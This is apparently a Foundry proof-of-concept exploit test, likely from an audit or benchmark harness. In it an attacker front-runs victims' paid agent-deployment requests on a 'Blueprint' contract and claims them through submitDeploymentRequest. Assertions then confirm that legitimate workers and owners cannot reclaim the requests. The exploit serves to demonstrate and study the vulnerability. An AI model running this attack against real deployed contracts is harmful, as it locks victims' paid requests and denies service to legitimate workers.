// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L07_r1 is ExhibitHarness {
    address victim1 = makeAddr("victim1");
    address victim2 = makeAddr("victim2");
    address legitWorker = makeAddr("legitWorker");
    address attacker = makeAddr("attackerWorker");

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim1, 1000e18);
        mockToken.mint(victim2, 1000e18);
        vm.prank(victim1);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(victim2);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createAgent(address u, bytes32 pid) internal returns (bytes32 reqId) {
        vm.prank(u);
        reqId = blueprint.createAgentWithToken(
            pid, "proposalBase64", dummyAddress, "https://server.crestal.network", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _setup();
        _attacker(attacker);
        _victim(victim1);
        _victim(victim2);
        _protocol(address(blueprint));

        // legitimate operation before attack: paid agent creation, worker claims it
        bytes32 pid1 = keccak256("project-victim1");
        bytes32 reqA = _createAgent(victim1, pid1);
        bytes memory data = abi.encodeCall(
            BlueprintCore.submitDeploymentRequest, (pid1, reqA)
        );
        vm.prank(legitWorker);
        (bool okBefore,) = address(blueprint).call(data);
        assertTrue(okBefore, "probe before failed");

        // two fresh paid requests created in the same block by victim2
        bytes32 pid2 = keccak256("project-victim2-a");
        bytes32 pid3 = keccak256("project-victim2-b");
        bytes32 reqB = _createAgent(victim2, pid2);
        bytes32 reqC = _createAgent(victim2, pid3);

        // attacker batch-claims both requests before any legitimate worker
        vm.startPrank(attacker);
        blueprint.submitDeploymentRequest(pid2, reqB);
        blueprint.submitDeploymentRequest(pid3, reqC);
        vm.stopPrank();

        (, address wB,) = _status(reqB);
        (, address wC,) = _status(reqC);
        assertEq(wB, attacker, "attacker did not claim reqB");
        assertEq(wC, attacker, "attacker did not claim reqC");

        // fresh legitimate operation of the same kind now blocked
        vm.prank(legitWorker);
        (bool okAfter,) = address(blueprint).call(
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, reqB))
        );
        assertFalse(okAfter, "legit worker could still claim attacker-held request");

        // no reassignment path: even the project owner cannot free the request
        vm.prank(victim2);
        (bool okReassign,) = address(blueprint).call(
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (pid2, reqB))
        );
        assertFalse(okReassign, "unexpected reassignment path");
    }

    function _status(bytes32 reqId) internal view returns (uint8, address, string memory) {
        (BlueprintCore.Status s, address w) = blueprint.requestDeploymentStatus(reqId);
        return (uint8(s), w, blueprint.getDeploymentProof(reqId));
    }
}
